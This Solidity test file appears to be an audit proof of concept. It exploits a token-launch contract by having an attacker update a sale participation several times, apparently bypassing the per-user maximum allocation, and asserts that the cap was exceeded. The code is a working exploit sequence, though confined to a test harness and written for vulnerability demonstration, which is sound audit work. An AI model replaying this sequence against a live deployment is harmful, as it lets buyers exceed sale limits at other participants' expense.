// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_666_L00_r3 is ExhibitHarness {
    bytes32 constant ATTACK_GROUP = keccak256("attack-group");
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));

        vm.prank(user1);
        currency.transfer(ATTACKER, 1000 * 10 ** launch.tokenDecimals());

        _createLowPriceGroup();
        _attack();
    }

    function _createLowPriceGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 250_000_000_000_000_000, // 0.25
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 1000 * 10 ** launch.tokenDecimals(),
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(ATTACK_GROUP, address(currency), cfg, settings);
    }

    function _attack() private {
        uint256 dec = launch.tokenDecimals();
        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");
        bytes32 p3 = keccak256("p3");
        bytes32 uid = keccak256("attacker-user");

        vm.startPrank(ATTACKER);
        currency.approve(address(launch), type(uint256).max);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: ATTACK_GROUP,
            launchParticipationId: p1,
            userId: uid,
            userAddress: ATTACKER,
            tokenAmount: 750 * 10 ** dec,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        launch.participate(req, _signRequest(abi.encode(req)));

        UpdateParticipationRequest memory u1 = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: ATTACK_GROUP,
            prevLaunchParticipationId: p1,
            newLaunchParticipationId: p2,
            userId: uid,
            userAddress: ATTACKER,
            tokenAmount: 500 * 10 ** dec,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        launch.updateParticipation(u1, _signRequest(abi.encode(u1)));

        UpdateParticipationRequest memory u2 = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: ATTACK_GROUP,
            prevLaunchParticipationId: p2,
            newLaunchParticipationId: p3,
            userId: uid,
            userAddress: ATTACKER,
            tokenAmount: 1750 * 10 ** dec,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        launch.updateParticipation(u2, _signRequest(abi.encode(u2)));
        vm.stopPrank();

        ParticipationInfo memory info = launch.getParticipationInfo(p3);
        assertGt(info.tokenAmount, 1000 * 10 ** dec, "max per user bypassed");
    }
}
